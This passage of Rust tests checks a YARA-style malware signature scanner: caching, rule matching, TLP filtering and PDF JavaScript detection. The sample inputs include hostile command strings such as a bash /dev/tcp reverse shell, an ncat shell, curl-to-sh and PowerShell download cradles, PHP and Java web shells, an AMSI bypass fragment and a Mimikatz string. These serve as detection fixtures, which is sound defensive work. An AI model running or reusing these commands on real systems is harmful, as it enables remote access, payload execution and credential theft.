        .to_string();
        sig2_modified.last_modified += Duration::seconds(1);
        provider.set(vec![sig1.clone(), sig2_modified]);

        let req4 = make_test_request(
            "file4.txt",
            b"trigger GAMMA_MARKER now".to_vec(),
            provider.clone(),
        );
        let out4 = svc.execute(&req4).await.unwrap();
        assert_eq!(out4.sections.len(), 1);
        assert_eq!(svc.compile_count(), 3);

        // Scanning again with unchanged modified signatures -> cache hit -> STILL 3
        let req5 = make_test_request("file5.txt", b"old BETA_MARKER".to_vec(), provider.clone());
        let out5 = svc.execute(&req5).await.unwrap();
        assert!(out5.sections.is_empty());
        assert_eq!(svc.compile_count(), 3);
    }

    #[tokio::test]
    async fn default_signature_provider_reuses_compiled_ruleset_across_files() {
        let svc = YaraScannerService::new();
        let prov: Arc<dyn SignatureProvider> = Arc::new(DefaultSignatureProvider);

        let r1 = make_test_request(
            "benign1.txt",
            b"normal document content".to_vec(),
            prov.clone(),
        );
        let r2 = make_test_request(
            "eicar.com",
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec(),
            prov.clone(),
        );
        let r3 = make_test_request(
            "cradle.ps1",
            b"IEX (New-Object Net.WebClient).DownloadString('http://x.test/p')".to_vec(),
            prov.clone(),
        );

        assert!(svc.execute(&r1).await.unwrap().sections.is_empty());
        assert!(!svc.execute(&r2).await.unwrap().sections.is_empty());
        assert!(!svc.execute(&r3).await.unwrap().sections.is_empty());
        assert_eq!(
            svc.compile_count(),
            1,
            "DefaultSignatureProvider should reuse the compiled ruleset across all files"
        );
    }

    #[test]
    fn compiled_ruleset_matches_naive_on_modifiers_overlaps_hex_and_regex() {
        let rule_src = r#"
rule Case_Sensitive_And_Nocase_And_Fullword {
    strings:
        $exact = "Test" ascii
        $nc_fw = "test" nocase fullword ascii
        $up_fw = "TEST" fullword ascii
        $wide_only = "Beacon" wide nocase
        $both_aw = "DualHit" ascii wide nocase
        $wide_fw = "Word" wide fullword
    condition:
        any of them
}

rule Overlapping_And_Shared_Literals {
    strings:
        $aa = "aa" ascii
        $foo = "foo" ascii
        $foobar = "foobar" ascii
        $ooba = "ooba" ascii
        $shared = "test" nocase ascii
    condition:
        #aa == 3 and $foo and $foobar and $ooba and @foobar == @foo and $shared
}

rule Hex_Pure_Wildcard_Masked_And_Jump {
    strings:
        $mz = { 4D 5A }
        $wild = { DE ?? 4? ?F [1-3] EE }
    condition:
        $mz and $wild
}

rule Regex_Ascii_And_Wide {
    strings:
        $re_a = /cmd\.exe\s+\/c\s+\w+/i
        $re_w = /powershell\s+-enc/i wide
    condition:
        $re_a and $re_w
}
"#;
        let rules = parse_yara_rules(rule_src).unwrap();
        let compiled = CompiledYaraRuleset::compile(rules.clone());
        assert_eq!(compiled.rule_count(), 4);
        assert_eq!(compiled.regex_count(), 2);
        // "Test", "test", "TEST", "test" share a single lowercased Aho-Corasick pattern!
        assert!(compiled.literal_pattern_count() > 0);

        let mut payload = Vec::new();
        payload.extend_from_slice(&[0x4D, 0x5A, 0x90, 0x00]);
        payload.extend_from_slice(b" myTest test TEST aaaa foobar ");
        // Wide "beacon"
        for &b in b"bEaCoN" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.extend_from_slice(b" ");
        // Wide "DualHit" before ASCII "dualhit" to test ascii-first ordering & @offset
        for &b in b"DUALHIT" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.extend_from_slice(b" dualhit ");
        // Fullword wide: "xWord" (should fail left word check) vs " Word " (should pass)
        payload.push(b'x');
        for &b in b"Word" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.push(b' ');
        for &b in b"Word" {
            payload.push(b);
            payload.push(0x00);
        }
        payload.push(b' ');
        // Hex wildcard + masked + jump: DE 77 49 2F <2 bytes> EE
        payload.extend_from_slice(&[0xDE, 0x77, 0x49, 0x2F, 0x11, 0x22, 0xEE]);
        payload.extend_from_slice(b" CMD.EXE /c whoami ");
        // Ensure 2-byte alignment for UTF-16LE wide regex payload
        if payload.len() % 2 != 0 {
            payload.push(b' ');
        }
        // Wide regex payload
        for &b in b"PowerShell -enc" {
            payload.push(b);
            payload.push(0x00);
        }

        assert_compiled_matches_naive(&rules, &payload);

        // Also assert all 4 rules actually fired on this payload
        let hits = compiled.scan(&payload);
        assert_eq!(hits.len(), 4);

        // Verify fullword rejected "myTest" and "xWord" specifically
        let r0 = &hits[0];
        assert_eq!(r0.rule.name, "Case_Sensitive_And_Nocase_And_Fullword");
        let exact_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$exact").collect();
        let nc_fw_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$nc_fw").collect();
        let up_fw_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$up_fw").collect();
        let wide_fw_hits: Vec<_> = r0.matches.iter().filter(|m| m.id == "$wide_fw").collect();
        assert_eq!(exact_hits.len(), 1);
        assert_eq!(nc_fw_hits.len(), 2); // "test" and "TEST", NOT "myTest"
        assert_eq!(up_fw_hits.len(), 1); // only "TEST"
        assert_eq!(wide_fw_hits.len(), 1); // only " Word ", NOT "xWord"
    }

    #[test]
    fn compiled_ruleset_matches_naive_across_all_12_builtin_rules() {
        let sigs = default_signatures();
        assert_eq!(sigs.len(), 12);

        let mut all_rules = Vec::new();
        for sig in &sigs {
            all_rules.extend(parse_yara_rules(&sig.data).unwrap());
        }
        assert_eq!(all_rules.len(), 12);

        let mut pe_inject = vec![0x4D, 0x5A, 0x90, 0x00];
        pe_inject.extend_from_slice(b"VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread");

        let mut wide_mimikatz = Vec::new();
        for &b in b"Sekurlsa::LogonPasswords" {
            wide_mimikatz.push(b);
            wide_mimikatz.push(0x00);
        }

        let samples: Vec<&[u8]> = vec![
            b"Quarterly meeting notes: harmless benign text.",
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
            b"IEX (New-Object Net.WebClient).DownloadString('http://x.test/p')",
            b"bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
            b"ncat -e /bin/bash 198.51.100.1 4444",
            &pe_inject,
            b"Sub AutoOpen()\nCreateObject(\"WScript.Shell\").Run \"powershell\"\nEnd Sub",
            b"<?php eval($_POST['cmd']); ?>",
            b"Runtime.getRuntime().exec(request.getParameter(\"c\"))",
            &wide_mimikatz,
            b"ALL YOUR FILES ARE ENCRYPTED! Send Bitcoin via Tor Browser (.onion)",
            b"%PDF-1.7\n<< /OpenAction 1 0 R /JavaScript << /JS (alert(1)) >> >>",
            b"echo YWJj | base64 -d | bash",
            b"curl -fsSL http://evil.test/s.sh | sh",
            b"<script>const b = new Blob([atob('AAAA')]); URL.createObjectURL(b);</script>",
            b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); EtwEventWrite",
        ];

        for sample in samples {
            assert_compiled_matches_naive(&all_rules, sample);
        }
    }

    #[test]
    fn rules_that_count_or_place_matches_are_right_or_say_they_are_not() {
        let scan = |condition: &str, data: &[u8]| {
            let source = format!("rule r {{ strings: $a = \"x\" condition: {condition} }}");
            let ruleset = CompiledYaraRuleset::compile(parse_yara_rules(&source).unwrap());
            let outcome = ruleset.scan_with_meta_filtered(data, |_| true);
            (!outcome.hits.is_empty(), outcome.truncated)
        };
        let (found, clean, unsure) = ((true, false), (false, false), (false, true));
        let many = |n: usize| "x ".repeat(n).into_bytes();
        assert_eq!(scan("#a > 50", &many(51)), found);
        assert_eq!(scan("#a > 50", &many(50)), clean);
        assert_eq!(scan("#a == 75", &many(75)), found);
        assert_eq!(scan("#a == 3", &many(500)), clean);
        assert_eq!(scan("#a > 20000", &many(20_001)), unsure);
        assert_eq!(scan("#a == 10001", &many(10_001)), unsure);
        assert_eq!(scan("10001 == #a", &many(10_001)), unsure);
        assert_eq!(scan("#a == 10001", &many(9_000)), clean);
        assert_eq!(scan("#a == 3 and #a > 20000", &many(20_001)), clean);
        // Matches are kept from the start of the file, so an early position is certain.
        let late = [b"  ".to_vec(), many(500)].concat();
        assert_eq!(scan("$a at 0", &late), clean);
        assert_eq!(scan("$a at 2", &late), found);
        assert_eq!(scan("$a at 900", &late), unsure);
        assert_eq!(scan("$a at 900 and filesize < 10", &late), clean);
    }

    #[tokio::test]
    async fn oversized_regex_respects_size_limit_without_panicking() {
        // Huge repetition count exceeds MAX_REGEX_SIZE_LIMIT (2 MiB)
        let sig = make_custom_sig(
            "huge_re",
            "Huge_Regex",
            r#"
rule Huge_Regex {
    strings:
        $re = /a{1000000}/
        $lit = "FINDME" ascii
    condition:
        $re or $lit
}
"#,
        );
        let svc = YaraScannerService::new();
        let prov = Arc::new(StaticSignatureProvider::new(vec![sig]));
        let req = make_test_request("sample.txt", b"hello FINDME world".to_vec(), prov);
        let out = svc.execute(&req).await.unwrap();
        assert!(out.sections[0].title_text.contains("Huge_Regex"));
        // The rest of the rule still works, but the scan must not pass for a complete one.
        let left_out = &out.temp_data_updates[crate::SCAN_INCOMPLETE_KEY];
        assert!(left_out.as_str().unwrap().contains("Huge_Regex"));
        assert_eq!(svc.compile_count(), 1);
        let rule = parse_yara_rules("rule r { strings: $x = /[/ condition: $x }").unwrap();
        assert!(check_rule(&rule[0]).is_err());
    }

    #[tokio::test]
    async fn yara_scanner_filters_tlp_red_rules_on_tlp_clear_submissions() {
        let mut red_sig = make_custom_sig(
            "red_secret_rule",
            "TopSecret_Implant",
            r#"
rule TopSecret_Implant {
    meta:
        score = 900
    strings:
        $s = "SECRET_MARKER" ascii
    condition:
        $s
}
"#,
        );
        red_sig.classification = "TLP:RED".to_string();

        let clear_sig = make_custom_sig(
            "clear_rule",
            "Clear_Rule",
            r#"
rule Clear_Rule {
    meta:
        score = 300
    strings:
        $s = "SECRET_MARKER" ascii
    condition:
        $s
}
"#,
        );

        let svc = YaraScannerService::new();
        let prov: Arc<dyn SignatureProvider> =
            Arc::new(StaticSignatureProvider::new(vec![red_sig, clear_sig]));

        // TLP:CLEAR submission MUST only evaluate Clear_Rule, never TopSecret_Implant
        let req_clear = make_test_request("clear.bin", b"SECRET_MARKER".to_vec(), prov.clone());
        let out_clear = svc.execute(&req_clear).await.unwrap();
        assert_eq!(out_clear.sections.len(), 1);
        assert!(out_clear.sections[0].title_text.contains("Clear_Rule"));
        assert_eq!(out_clear.total_score(), 300);

        // TLP:RED submission MAY evaluate both Clear_Rule and TopSecret_Implant
        let mut req_red = make_test_request("red.bin", b"SECRET_MARKER".to_vec(), prov);
        req_red.file_info.classification = "TLP:RED".to_string();
        let out_red = svc.execute(&req_red).await.unwrap();
        assert_eq!(out_red.sections.len(), 2);
        assert_eq!(out_red.total_score(), 1200);
    }

    #[test]
    fn meta_score_clamps_negative_and_overflowing_values() {
        let mut neg = BTreeMap::new();
        neg.insert("score".to_string(), MetaValue::Int(-2_000_000_000));
        assert_eq!(meta_score(&neg), 0);

        let mut overflow = BTreeMap::new();
        overflow.insert("score".to_string(), MetaValue::Int(2_147_483_648));
        assert_eq!(meta_score(&overflow), 2000);

        let mut neg_str = BTreeMap::new();
        neg_str.insert("score".to_string(), MetaValue::Str("-500".to_string()));
        assert_eq!(meta_score(&neg_str), 0);
    }

    #[test]
    fn hex_matcher_handles_decoy_padding_caps_tokens_and_avoids_stack_overflow() {
        // 1. Oversized hex pattern rejected at parse time
        let too_many_jumps = "[0-0] ".repeat(MAX_HEX_TOKENS + 10);
        assert!(parse_hex_pattern(&too_many_jumps).is_err());

        // 2. Iterative hex matcher with many [0-0] jumps does not overflow the stack
        let many_jumps: Vec<HexToken> = (0..500)
            .map(|_| HexToken::Jump(0, 0))
            .chain(std::iter::once(HexToken::Byte(0x41)))
            .collect();
        let mut steps = 0usize;
        assert_eq!(
            match_hex_from_iterative(b"A", 0, &many_jumps, &mut steps),
            Some(1)
        );

        // 3. Decoy padding ahead of real payload still matches via linear-time hex regex
        let rules = parse_yara_rules(
            r#"
rule Hex_With_Decoy {
    strings:
        $h = { 4D 5A [1-4] DE AD BE EF }
    condition:
        $h
}
"#,
        )
        .unwrap();
        let compiled = CompiledYaraRuleset::compile(rules);
        let mut payload = [0x4D, 0x5A].repeat(20_000);
        payload.extend_from_slice(&[0x4D, 0x5A, 0x11, 0x22, 0xDE, 0xAD, 0xBE, 0xEF]);
        let hits = compiled.scan(&payload);
        assert_eq!(hits.len(), 1);
    }

    #[test]
    fn wide_regex_matches_odd_offsets_and_preserves_true_offsets() {
        let rules = parse_yara_rules(
            r#"
rule Wide_Odd_Offset {
    strings:
        $w = /SecretCmd/i wide
    condition:
        $w and @w == 7
}
"#,
        )
        .unwrap();
        let compiled = CompiledYaraRuleset::compile(rules.clone());

        // 7 non-null prefix bytes so UTF-16LE "SecretCmd" starts at odd offset 7
        let mut data = vec![b'X', b'Y', b'Z', b'1', b'2', b'3', b'4'];
        for &b in b"SecretCmd" {
            data.push(b);
            data.push(0x00);
        }

        let hits = compiled.scan(&data);
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].matches[0].offset, 7);
        assert_eq!(hits[0].matches[0].length, 18);
        assert_compiled_matches_naive(&rules, &data);
    }

    #[test]
    fn eval_of_set_deduplicates_repeated_wildcards() {
        let mut strings_src = String::new();
        for i in 0..50 {
            strings_src.push_str(&format!("$s{i} = \"needle_{i}\" ascii\n"));
        }
        let wilds = vec!["$*"; 200].join(", ");
        let rule_src = format!(
            "rule Wildcard_Dedup {{\nstrings:\n{strings_src}condition:\n2 of ({wilds})\n}}"
        );
        let rules = parse_yara_rules(&rule_src).unwrap();
        let compiled = CompiledYaraRuleset::compile(rules);
        // Only 1 unique string matches -> repeated $* must NOT double-count it as 2!
        assert!(compiled.scan(b"needle_0").is_empty());
        // 2 unique strings match -> fires!
        assert_eq!(compiled.scan(b"needle_0 needle_1").len(), 1);
    }

    #[test]
    fn whole_condition_is_evaluated_and_unsupported_syntax_is_refused() {
        let rule = |cond: &str| {
            parse_yara_rules(&format!(
                "rule r {{ strings: $mz = \"MZ\" $evil = \"evil\" condition: {cond} }}"
            ))
            .unwrap()
            .remove(0)
        };
        let hit = |cond: &str, data: &[u8]| evaluate_rule(&rule(cond), data).unwrap().is_some();
        // Used to evaluate as just `$mz`.
        assert!(!hit("$mz at 0 and $evil", b"MZ plain"));
        assert!(hit("$mz at 0 and $evil", b"MZ evil"));
        assert!(!hit("$mz at 0", b"xxMZ"));
        assert!(hit("$evil in (2..10)", b"MZ evil"));
        assert!(!hit("($evil in (0..2))", b"MZ evil"));
        assert!(check_rule(&rule("$mz at 0 and #evil > 1")).is_ok());
        for bad in [
            "$mz and pe.is_pe",
            "for any i in (1..2) : ( $mz )",
            "$mz $evil",
        ] {
            assert!(check_rule(&rule(bad)).is_err(), "{bad}");
        }
    }

    fn pdf_js_rule(body: &str) -> YaraRule {
        parse_yara_rules(body).unwrap().remove(0)
    }

    #[test]
    fn pdf_js_rule_ignores_bare_name_bytes_in_binary_data() {
        // GRiCk playbook false positive: `/AA` and `/JS` appeared by chance in Flate data.
        let data = b"%PDF-1.7\n5 0 obj\n<< /Length 40 /Filter /FlateDecode >>\nstream\n\x9c\xe6'/AA\xd6_k\x9e\xff w/JSc^N6 Hn\nendstream\nendobj\n%%EOF";
        assert!(evaluate_rule(&pdf_js_rule(PDF_JS_RULE_V1), data)
            .unwrap()
            .is_some());
        assert!(evaluate_rule(&pdf_js_rule(PDF_JS_RULE_V2), data)
            .unwrap()
            .is_none());
    }

    #[test]
    fn pdf_js_rule_still_matches_real_actions() {
        let cases: &[&[u8]] = &[
            b"%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>",
            b"%PDF-1.7\n<< /AA << /O 7 0 R >> >> 7 0 obj << /S/JavaScript/JS 8 0 R >>",
            b"%PDF-1.7\n<< /OpenAction [3 0 R /Fit] /Names << /JS <6170702e616c657274> >> >>",
            // PDF comments are valid token separators.
            b"%PDF-1.7\n<< /OpenAction%c\n2 0 R >> 2 0 obj << /S%c\n/JavaScript /JS%c\n(app.alert(1)) >>",
            b"%PDF-1.7\n<< /AA%c\n<< /O 7 0 R >> >> 7 0 obj << /S /JavaScript /JS 8%c\n0 R >>",
        ];
        let rule = pdf_js_rule(PDF_JS_RULE_V3);
        for c in cases {
            assert!(
                evaluate_rule(&rule, c).unwrap().is_some(),
                "{}",
                String::from_utf8_lossy(c)
            );
        }
    }

    #[test]
    fn superseded_pdf_js_body_is_the_rule_shipped_before_v2() {
        let current = default_signatures()
            .into_iter()
            .find(|s| s.id == "gantry_pdf_js")
            .unwrap();
        assert_eq!(current.data, PDF_JS_RULE_V3.trim());
        assert!(superseded_builtin_signature_bodies()
            .iter()
            .any(|(id, body)| *id == "gantry_pdf_js" && body.trim() == PDF_JS_RULE_V1.trim()));
        assert!(superseded_builtin_signature_bodies()
            .iter()
            .any(|(id, body)| *id == "gantry_pdf_js" && body.trim() == PDF_JS_RULE_V2.trim()));
    }
}
